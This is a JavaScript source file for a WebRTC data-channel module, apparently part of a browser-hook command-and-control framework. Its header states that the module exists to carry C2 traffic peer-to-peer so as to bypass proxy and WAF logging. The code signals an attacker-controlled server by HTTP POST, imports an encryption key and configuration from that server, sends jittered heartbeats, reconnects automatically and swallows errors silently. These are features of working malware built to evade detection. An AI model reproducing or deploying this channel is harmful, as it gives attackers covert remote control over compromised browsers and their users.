/**
 * webrtc.js - WebRTC data channel for P2P C2 communications.
 * Uses RTCPeerConnection with data channels to bypass proxy/WAF logging.
 * Signaling performed via initial HTTP POST or existing WebSocket channel.
 * Inherits AES-GCM encryption from Channel base.
 */

class WebRTCChannel extends Channel {
  constructor(c2Base, fingerprint, opts = {}) {
    super(opts);
    this._c2Base = c2Base.replace(/\/+$/, '');
    this._fingerprint = fingerprint;
    this._pc = null;
    this._dataChannel = null;
    this._intentionalClose = false;
    this._reconnectDelay = 2000;
    this._maxReconnectDelay = 60000;
    this._reconnectTimer = null;
    this._heartbeatId = null;

    this._iceConfig = opts.iceConfig || {
      iceServers: [
        { urls: 'stun:stun.nextcloud.com:443' }
      ]
    };

    this._signalUrl = opts.signalUrl || (this._c2Base + '/api/hook/signal');

    this._channelLabel = opts.channelLabel || 'dc0';
  }

  async connect() {
    this._intentionalClose = false;
    await this._setupPeerConnection();
  }

  /**
   * Set up the RTCPeerConnection and create a data channel.
   */
  async _setupPeerConnection() {
    this._cleanup();

    this._pc = new RTCPeerConnection(this._iceConfig);

    // Create data channel (offerer side)
    this._dataChannel = this._pc.createDataChannel(this._channelLabel, {
      ordered: true
    });
    this._dataChannel.binaryType = 'arraybuffer';

    this._bindDataChannelEvents(this._dataChannel);

    // Gather ICE candidates and send with offer
    const iceCandidates = [];
    this._pc.onicecandidate = (event) => {
      if (event.candidate) {
        iceCandidates.push(event.candidate);
      }
    };

    this._pc.oniceconnectionstatechange = () => {
      const state = this._pc.iceConnectionState;
      if (state === 'disconnected' || state === 'failed' || state === 'closed') {
        this._connected = false;
        this._stopHeartbeat();
        if (!this._intentionalClose) {
          this._scheduleReconnect();
        }
      }
    };

    // Create offer
    const offer = await this._pc.createOffer();
    await this._pc.setLocalDescription(offer);

    // Wait for ICE gathering to complete (or timeout)
    await this._waitForICE();

    // Send offer + candidates to C2 signaling server
    const answer = await this._signal({
      type: 'offer',
      fingerprint: this._fingerprint,
      sdp: this._pc.localDescription.sdp,
      candidates: iceCandidates.map(c => c.toJSON ? c.toJSON() : c)
    });

    if (!answer || answer.type !== 'answer') {
      throw new Error('WebRTC signaling failed: no answer received');
    }

    // Apply answer
    await this._pc.setRemoteDescription(new RTCSessionDescription({
      type: 'answer',
      sdp: answer.sdp
    }));

    // Add remote ICE candidates if provided
    if (answer.candidates && Array.isArray(answer.candidates)) {
      for (const candidate of answer.candidates) {
        try {
          await this._pc.addIceCandidate(new RTCIceCandidate(candidate));
        } catch (_) {}
      }
    }

    // Handle session config from signaling response
    if (answer.key) {
      const keyBytes = Uint8Array.from(atob(answer.key), c => c.charCodeAt(0));
      await this._importKey(keyBytes);
      this._sessionId = answer.sid || null;
      if (answer.config) this._dispatch({ type: 'config', data: answer.config });
    }
  }

  /**
   * Wait for ICE gathering to complete, with timeout.
   */
  _waitForICE() {
    return new Promise((resolve) => {
      if (this._pc.iceGatheringState === 'complete') {
        resolve();
        return;
      }
      const timeout = setTimeout(resolve, 3000);
      this._pc.onicegatheringstatechange = () => {
        if (this._pc.iceGatheringState === 'complete') {
          clearTimeout(timeout);
          resolve();
        }
      };
    });
  }

  /**
   * Bind data channel open/close/message events.
   */
  _bindDataChannelEvents(channel) {
    channel.onopen = () => {
      this._connected = true;
      this._reconnectDelay = 2000;
      this._startHeartbeat();
      this._flushQueue();
    };

    channel.onclose = () => {
      this._connected = false;
      this._stopHeartbeat();
      if (!this._intentionalClose) {
        this._scheduleReconnect();
      }
    };

    channel.onerror = () => {};

    channel.onmessage = async (event) => {
      try {
        const parsed = await this._parsePayload(event.data);
        this._dispatch(parsed);
      } catch (_) {}
    };
  }

  /**
   * Send signaling data to C2 via HTTP POST.
   */
  async _signal(data) {
    const resp = await fetch(this._signalUrl, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data)
    });

    if (!resp.ok) throw new Error('Signaling request failed: ' + resp.status);
    return resp.json();
  }

  /**
   * Transmit encrypted payload over the data channel.
   */
  async _transmit(payload) {
    if (!this._dataChannel || this._dataChannel.readyState !== 'open') {
      throw new Error('WebRTC data channel not open');
    }
    this._dataChannel.send(payload);
  }

  _startHeartbeat() {
    this._stopHeartbeat();
    const tick = () => {
      if (!this._connected) return;
      this._sendHeartbeat();
      const delay = 30000 + Math.floor(Math.random() * 90000);
      this._heartbeatId = setTimeout(tick, delay);
    };
    const initial = 30000 + Math.floor(Math.random() * 90000);
    this._heartbeatId = setTimeout(tick, initial);
  }

  async _sendHeartbeat() {
    try {
      await this.send({
        type: 'heartbeat',
        sid: this._sessionId,
        data: { ts: Date.now() }
      });
    } catch (_) {}
  }

  _stopHeartbeat() {
    if (this._heartbeatId !== null) {
      clearTimeout(this._heartbeatId);
      this._heartbeatId = null;
    }
  }

  _scheduleReconnect() {
    if (this._reconnectTimer) clearTimeout(this._reconnectTimer);
    const jitter = Math.floor(Math.random() * this._reconnectDelay * 0.3);
    const delay = this._reconnectDelay + jitter;
    this._reconnectTimer = setTimeout(() => {
      this._reconnectDelay = Math.min(this._reconnectDelay * 2, this._maxReconnectDelay);
      this._setupPeerConnection().catch(() => {});
    }, delay);
  }

  _cleanup() {
    if (this._dataChannel) {
      try { this._dataChannel.close(); } catch (_) {}
      this._dataChannel = null;
    }
    if (this._pc) {
      try { this._pc.close(); } catch (_) {}
      this._pc = null;
    }
  }

  disconnect() {
    this._intentionalClose = true;
    this._stopHeartbeat();
    if (this._reconnectTimer) {
      clearTimeout(this._reconnectTimer);
      this._reconnectTimer = null;
    }
    this._cleanup();
    super.disconnect();
  }

  clearSensitiveData() {
    this._encKey = null;
    this._sessionId = null;
    this._queue.length = 0;
  }
}

if (typeof module !== 'undefined' && module.exports) {
  module.exports = WebRTCChannel;
}
